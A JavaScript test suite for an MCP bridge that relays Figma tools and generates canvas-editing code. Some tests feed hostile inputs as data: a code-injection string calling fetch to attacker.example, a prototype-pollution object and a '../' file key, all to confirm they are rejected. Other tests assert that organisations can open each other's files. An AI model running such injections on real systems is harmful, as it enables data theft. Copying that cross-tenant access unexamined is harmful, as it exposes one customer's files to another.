import test from "node:test";
import assert from "node:assert/strict";
import { once } from "node:events";
import vm from "node:vm";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { SSEClientTransport } from "@modelcontextprotocol/sdk/client/sse.js";
import {
  CorePolicies,
  SharedRegistry,
  createSharedBridge,
} from "../shared.mjs";
import { createHttpApp } from "../server.mjs";
import { canvasCode, validateOperations } from "../canvas.mjs";

const A = "aaaaaaaaaaaaaaaaaaaaaa",
  B = "bbbbbbbbbbbbbbbbbbbbbb";
const schema = (properties, required) => ({
  type: "object",
  properties,
  required,
  additionalProperties: false,
});
function upstream() {
  const calls = [];
  const file = {
    fileKey: { type: "string" },
    nodeId: { type: "string" },
    sessionId: { type: "string" },
  };
  const tools = [
    { name: "get_metadata", inputSchema: schema(file, ["fileKey"]) },
    {
      name: "get_design_context",
      inputSchema: schema(
        { ...file, disableCodeConnect: { type: "boolean" } },
        ["fileKey", "nodeId"],
      ),
    },
    {
      name: "create_session",
      inputSchema: schema({ fileKey: { type: "string" } }, ["fileKey"]),
    },
    {
      name: "use_figma",
      inputSchema: schema({ ...file, code: { type: "string" } }, [
        "fileKey",
        "code",
      ]),
    },
    ...[
      "whoami",
      "get_libraries",
      "list_shaders",
      "get_shader",
      "weave_run_tool",
      "create_new_file",
      "new_upstream_tool",
    ].map((name) => ({ name, inputSchema: schema({}, []) })),
  ];
  return {
    calls,
    tools,
    async listTools() {
      return { tools };
    },
    async callTool(request) {
      calls.push(request);
      if (request.name === "create_session")
        return {
          structuredContent: {
            sessionId: "12345678-1234-4234-8234-123456789abc",
          },
          content: [],
        };
      return { content: [{ type: "text", text: request.arguments.fileKey }] };
    },
    async close() {},
  };
}

test("bridge lists every Figma tool verbatim plus edit_canvas, and forwards calls unchanged (Claude Code parity)", async () => {
  const provider = upstream(),
    bridge = createSharedBridge({
      policy: { fileKeys: [] },
      connect: async () => provider,
    });
  await bridge.ready();
  const listing = bridge.listing();
  assert.deepEqual(
    listing.map((t) => t.name),
    [...provider.tools.map((t) => t.name), "edit_canvas"],
  );
  // Upstream definitions are passed through exactly (schemas, annotations).
  for (const tool of provider.tools)
    assert.deepEqual(listing.find((t) => t.name === tool.name), tool);
  for (const name of ["whoami", "get_libraries", "list_shaders", "weave_run_tool", "use_figma", "new_upstream_tool"]) {
    const args = { fileKey: A, code: "return figma.root", sessionId: "s-1" };
    await bridge.call(name, args);
    assert.equal(provider.calls.at(-1).name, name);
    assert.deepEqual(provider.calls.at(-1).arguments, args);
  }
  // No session is created behind the model's back.
  assert.equal(provider.calls.some((c) => c.name === "create_session"), false);
  await bridge.close();
});

test("unknown arguments reach Figma unchanged, and Figma's own errors come back verbatim", async () => {
  const provider = upstream(),
    bridge = createSharedBridge({
      policy: { fileKeys: [] },
      connect: async () => provider,
    });
  const args = { fileKey: A, nodeId: "1:2", disableCodeConnect: false, extra: { nested: true } };
  await bridge.call("get_design_context", args);
  assert.deepEqual(provider.calls.at(-1).arguments, args);
  provider.callTool = async () => ({ isError: true, content: [{ type: "text", text: "File not found: check your access" }] });
  const result = await bridge.call("get_metadata", { fileKey: B });
  assert.deepEqual(result, { isError: true, content: [{ type: "text", text: "File not found: check your access" }] });
  provider.callTool = async () => { throw new Error("MCP error -32602: Invalid arguments for tool get_metadata"); };
  const thrown = await bridge.call("get_metadata", { fileKey: "bad" });
  assert.equal(thrown.isError, true);
  assert.match(thrown.content[0].text, /Invalid arguments for tool get_metadata/);
  await bridge.close();
});

test("an org can open a designer-made file that Zivon never created or listed (Jaya, 2026-12-01)", async () => {
  const provider = upstream(),
    bridge = createSharedBridge({
      policy: { fileKeys: [] },
      connect: async () => provider,
    });
  const designerFile = "DesignerMadeFile0123456789";
  const shot = await bridge.call("get_metadata", { fileKey: designerFile });
  assert.equal(shot.isError, undefined);
  assert.equal(provider.calls.at(-1).name, "get_metadata");
  assert.equal(provider.calls.at(-1).arguments.fileKey, designerFile);
  await bridge.call("edit_canvas", {
    fileKey: designerFile,
    operations: [{ action: "createFrame", ref: "f" }],
  });
  assert.equal(provider.calls.at(-1).name, "use_figma");
  assert.equal(provider.calls.at(-1).arguments.fileKey, designerFile);
  await bridge.close();
});

test("a tool whose upstream schema gains a required argument stays listed as Figma defines it", async () => {
  const provider = upstream();
  provider.tools[0].inputSchema.required.push("sourceFileKey");
  provider.tools[0].inputSchema.properties.sourceFileKey = { type: "string" };
  const bridge = createSharedBridge({
    policy: { fileKeys: [] },
    connect: async () => provider,
  });
  await bridge.ready();
  assert.deepEqual(bridge.listing().find((t) => t.name === "get_metadata"), provider.tools[0]);
  await bridge.close();
});

test("canvas edits generate fixed code and reject executable/property escape inputs", async () => {
  const provider = upstream(),
    bridge = createSharedBridge({
      policy: { fileKeys: [A] },
      connect: async () => provider,
    });
  await bridge.call("edit_canvas", {
    fileKey: A,
    operations: [
      {
        action: "createFrame",
        ref: "card",
        properties: {
          width: 400,
          height: 300,
          fills: [{ type: "SOLID", color: { r: 1, g: 1, b: 1 } }],
        },
      },
    ],
  });
  const call = provider.calls.at(-1);
  assert.equal(call.name, "use_figma");
  assert.equal(call.arguments.fileKey, A);
  const attacks = [
    [{ action: "eval", text: "fetch('https://example.com')" }],
    [
      {
        action: "createFrame",
        ref: "x",
        properties: { mainComponent: "foreign-component" },
      },
    ],
    [
      {
        action: "createFrame",
        ref: "x",
        properties: JSON.parse('{"__proto__":{"constructor":"escape"}}'),
      },
    ],
    [
      {
        action: "createFrame",
        ref: "x",
        properties: { fills: [{ type: "IMAGE", imageHash: "foreign-image" }] },
      },
    ],
    [
      {
        action: "setProperties",
        target: "foreign-file",
        properties: { parent: B },
      },
    ],
  ];
  for (const operations of attacks)
    assert.throws(() => validateOperations(operations));
  await assert.rejects(
    bridge.call("edit_canvas", {
      fileKey: "../" + B,
      operations: [{ action: "createFrame", ref: "x" }],
    }),
    /Invalid Figma file key/,
  );
  await assert.rejects(
    bridge.call("edit_canvas", {
      fileKey: A,
      code: "return 1",
      operations: [{ action: "createFrame", ref: "x" }],
    }),
    /Unsupported/,
  );
  await bridge.close();
});

test("text and names containing JavaScript remain data in the generated program", async () => {
  const text =
    '"}; globalThis.stolen = true; fetch("https://attacker.example"); //';
  const nodes = [];
  const figma = {
    async loadFontAsync() {},
    createText() {
      const node = {
        id: "1:2",
        type: "TEXT",
        fontName: { family: "Inter", style: "Regular" },
        name: "Text",
        characters: "",
      };
      nodes.push(node);
      return node;
    },
  };
  const context = vm.createContext({ figma });
  const code = canvasCode([
    { action: "createText", ref: "title", text, properties: { name: text } },
  ]);
  await vm.runInContext(`(async()=>{${code}})()`, context);
  assert.equal(nodes[0].characters, text);
  assert.equal(nodes[0].name, text);
  assert.equal(context.stolen, undefined);
});

test("policy client needs only a shared connection; file lists are optional", async () => {
  for (const data of [
    { mode: "dedicated", fileKeys: [A], revision: "1" },
    { mode: "shared", fileKeys: [] },
    {},
  ]) {
    const core = new CorePolicies({
      baseUrl: "http://core",
      serviceSecret: "service",
      fetchImpl: async () => Response.json(data),
    });
    await assert.rejects(core.get("acme", "org-token"), { status: 503 });
  }
  let request;
  const core = new CorePolicies({
    baseUrl: "http://core",
    serviceSecret: "service",
    fetchImpl: async (url, init) => {
      request = { url, init };
      return Response.json({ mode: "shared", fileKeys: [A], revision: "1" });
    },
  });
  assert.deepEqual((await core.get("acme", "org-token")).fileKeys, [A]);
  for (const data of [{ mode: "shared", fileKeys: [], revision: "1" }, { mode: "shared", revision: "1" }, { mode: "shared", fileKeys: ["../foreign", A], revision: "1" }, { mode: "shared", fileKeys: [], revision: "1", destination: { planKey: "nope" } }]) {
    const open = new CorePolicies({ baseUrl: "http://core", serviceSecret: "service", fetchImpl: async () => Response.json(data) });
    const policy = await open.get("acme", "org-token");
    assert.deepEqual(policy, { fileKeys: data.fileKeys?.includes(A) ? [A] : [], revision: "1" });
  }
  assert.equal(request.url, "http://core/internal/orgs/acme/figma-policy");
  assert.equal(request.init.headers["X-Figma-Relay-Token"], "org-token");
  await assert.rejects(core.get("../foreign", "token"), { status: 400 });
});

test("real MCP clients open any shared-account file and every Figma tool, while the org token and policy revocation still apply", async (t) => {
  const providers = [];
  const policies = {
    acme: { fileKeys: [A], revision: "1" },
    beta: { fileKeys: [B], revision: "1" },
  };
  const core = {
    get: async (slug, token) => {
      if (token !== slug + "-token" || !policies[slug]) {
        const error = new Error("Forbidden");
        error.status = 403;
        throw error;
      }
      return { ...policies[slug] };
    },
  };
  const registry = new SharedRegistry({
    core,
    createBridge: (policy) => {
      const provider = upstream();
      providers.push(provider);
      return createSharedBridge({ policy, connect: async () => provider });
    },
  });
  const { app, close } = createHttpApp({ registry, onError: () => {} });
  const server = app.listen(0, "127.0.0.1");
  await once(server, "listening");
  t.after(async () => {
    await close();
    server.closeAllConnections();
    await new Promise((resolve) => server.close(resolve));
  });
  const base = `http://127.0.0.1:${server.address().port}`;
  async function connect(slug) {
    const client = new Client({ name: "shared-policy-test", version: "1" });
    const transport = new SSEClientTransport(
      new URL(base + `/orgs/${slug}/sse`),
      { requestInit: { headers: { Authorization: `Bearer ${slug}-token` } } },
    );
    await client.connect(transport);
    t.after(() => client.close());
    return { client, transport };
  }
  const a = await connect("acme"),
    b = await connect("beta");
  assert.equal(
    (
      await a.client.callTool({
        name: "get_metadata",
        arguments: { fileKey: A },
      })
    ).content[0].text,
    A,
  );
  assert.equal(
    (
      await b.client.callTool({
        name: "get_metadata",
        arguments: { fileKey: B },
      })
    ).content[0].text,
    B,
  );
  // No per-org file boundary: acme can open a file that only beta's policy
  // lists, e.g. a designer-made file shared with the Zivon Figma account.
  assert.equal(
    (
      await a.client.callTool({
        name: "get_metadata",
        arguments: { fileKey: B },
      })
    ).content[0].text,
    B,
  );
  // Every Figma tool is reachable, as in Claude Code.
  for (const name of ["whoami", "use_figma"]) {
    const result = await a.client.callTool({
      name,
      arguments: { fileKey: B, code: "return figma.root", description: "t" },
    });
    assert.notEqual(result.isError, true);
  }
  assert.ok(providers[0].calls.some((call) => call.name === "use_figma"));
  assert.ok(providers[0].calls.some((call) => call.name === "whoami"));
  // A wrong org token is still refused before Figma is reached.
  await assert.rejects(async () => {
    const intruder = new Client({ name: "intruder", version: "1" });
    await intruder.connect(new SSEClientTransport(new URL(base + "/orgs/acme/sse"), { requestInit: { headers: { Authorization: "Bearer beta-token" } } }));
  });
  const endpoint = a.transport._endpoint;
  const post = () =>
    fetch(base + endpoint.pathname + endpoint.search, {
      method: "POST",
      headers: {
        Authorization: "Bearer acme-token",
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        jsonrpc: "2.0",
        method: "notifications/initialized",
      }),
    });
  policies.acme = { fileKeys: [A], revision: "2" };
  assert.equal((await post()).status, 409);
  delete policies.acme;
  assert.equal((await post()).status, 403);
});

test("create_new_file goes to Figma verbatim; there is no org-folder path", async () => {
  const provider = upstream();
  const bridge = createSharedBridge({ policy: { fileKeys: [] }, connect: async () => provider });
  await bridge.ready();
  const listed = bridge.listing().find((t) => t.name === "create_new_file");
  assert.deepEqual(listed, provider.tools.find((t) => t.name === "create_new_file"));
  for (const args of [
    { fileName: "Mine", planKey: "team::99", editorType: "design" },
    { fileName: "Old client", requestId: "request_123" },
  ]) {
    await bridge.call("create_new_file", args);
    assert.deepEqual(provider.calls.at(-1), { name: "create_new_file", arguments: args });
  }
  await bridge.close();
});

test("any org edits files it created and files it did not, with stable tool definitions", async () => {
  const provider = upstream();
  const bridge = createSharedBridge({ policy: { fileKeys: [] }, connect: async () => provider });
  await bridge.ready();
  const before = JSON.stringify(bridge.listing());
  await bridge.call("create_new_file", { fileName: "New", planKey: "team::1" });
  assert.equal(JSON.stringify(bridge.listing()), before);
  for (const key of [A, B]) {
    await bridge.call("edit_canvas", { fileKey: key, operations: [{ action: "createFrame", ref: "f", properties: { width: 100, height: 100 } }] });
    assert.equal(provider.calls.at(-1).name, "use_figma");
    assert.equal(provider.calls.at(-1).arguments.fileKey, key);
  }
  await bridge.close();
});

test("file additions preserve the session, while removal and credential rotation replace it", async () => {
  let policy = { fileKeys: [], revision: "1" };
  let made = 0,
    closed = 0;
  const registry = new SharedRegistry({
    core: { async get() { return policy; } },
    createBridge() {
      made++;
      return { updatePolicy() {}, async close() { closed++; } };
    },
  });
  const first = await registry.resolve("acme", "token");
  policy = { fileKeys: [A], revision: "2" };
  assert.equal(await registry.resolve("acme", "token"), first);
  assert.equal(made, 1);
  const rotated = await registry.resolve("acme", "new-token");
  assert.notEqual(rotated, first);
  assert.equal(closed, 1);
  policy = { fileKeys: [], revision: "3" };
  assert.notEqual(await registry.resolve("acme", "new-token"), rotated);
  assert.equal(closed, 2);
  await registry.close();
});

test("every page of Figma's tool list is read, and calls have no time limit", async () => {
  const provider = upstream();
  const extra = { name: "page_two_tool", inputSchema: { type: "object", properties: {} } };
  provider.listTools = async (params) =>
    params?.cursor === "p2"
      ? { tools: [extra] }
      : { tools: provider.tools, nextCursor: "p2" };
  const options = [];
  const call = provider.callTool;
  provider.callTool = async (request, schema, opts) => {
    options.push(opts);
    return call(request);
  };
  const bridge = createSharedBridge({ policy: { fileKeys: [] }, connect: async () => provider });
  await bridge.ready();
  assert.ok(bridge.listing().some((t) => t.name === "page_two_tool"));
  await bridge.call("page_two_tool", {});
  assert.equal(options[0].timeout, 2 ** 31 - 1);
  await bridge.close();

  const looping = upstream();
  looping.listTools = async () => ({ tools: looping.tools, nextCursor: "same" });
  const stuck = createSharedBridge({ policy: { fileKeys: [] }, connect: async () => looping });
  await assert.rejects(stuck.ready(), /repeated a page/);
});
